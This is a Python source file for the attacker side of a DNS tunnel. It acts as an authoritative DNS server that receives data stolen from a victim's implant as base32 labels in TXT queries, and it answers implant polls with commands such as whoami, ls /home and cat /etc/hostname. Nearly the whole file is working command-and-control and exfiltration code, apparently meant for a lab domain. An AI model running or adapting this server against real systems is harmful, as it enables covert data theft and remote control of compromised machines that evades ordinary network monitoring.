"""
DNS tunnel server (attacker side), standard library only.

Acts as the authoritative server for a tunnel domain (default t.exfil.lab).
The implant on the victim encodes stolen data as base32 labels in TXT queries:

    <seq>.<base32 chunk>.<session>.t.exfil.lab   -> data upload
    p<seq>.<session>.t.exfil.lab                 -> poll for a command

Every query gets a TXT answer: an acknowledgement for uploads, or a short
base32 "command" for polls, which is how real DNS tunnels (iodine, dnscat2)
carry traffic in both directions.
"""

from __future__ import annotations

import argparse
import base64
import socket
import struct
import sys
import time

COMMANDS = [b"sleep 30", b"whoami", b"ls /home", b"cat /etc/hostname", b"exit"]


def parse_qname(data: bytes, offset: int = 12) -> tuple[str, int]:
    labels = []
    while True:
        n = data[offset]
        offset += 1
        if n == 0:
            break
        labels.append(data[offset:offset + n].decode("ascii", "replace"))
        offset += n
    return ".".join(labels), offset


def txt_answer(query: bytes, qend: int, text: bytes) -> bytes:
    qid = query[:2]
    flags = struct.pack(">H", 0x8400)            # response, authoritative
    counts = struct.pack(">HHHH", 1, 1, 0, 0)
    question = query[12:qend + 4]                # qname + qtype + qclass
    rdata = bytes([len(text)]) + text
    answer = b"\xc0\x0c" + struct.pack(">HHIH", 16, 1, 0, len(rdata)) + rdata
    return qid + flags + counts + question + answer


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--domain", default="t.exfil.lab")
    ap.add_argument("--port", type=int, default=53)
    args = ap.parse_args()
    suffix = "." + args.domain.lower()

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", args.port))
    print(f"dns tunnel server on udp/{args.port} for *{suffix}", flush=True)

    received = 0
    polls = 0
    while True:
        data, addr = sock.recvfrom(4096)
        if len(data) < 17:
            continue
        try:
            qname, qend = parse_qname(data)
        except IndexError:
            continue
        name = qname.lower()
        if not name.endswith(suffix):
            continue
        labels = name[: -len(suffix)].split(".")
        if labels and labels[0].startswith("p"):
            polls += 1
            cmd = COMMANDS[polls % len(COMMANDS)]
            reply = base64.b32encode(cmd).decode().rstrip("=").lower().encode()
        else:
            chunk = labels[1] if len(labels) >= 2 else ""
            received += len(chunk) * 5 // 8
            reply = f"ack{labels[0]}".encode()
        sock.sendto(txt_answer(data, qend, reply), addr)
        if (received + polls) % 50 == 0:
            print(f"{time.strftime('%H:%M:%S')} from {addr[0]}: ~{received} bytes, {polls} polls", flush=True)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
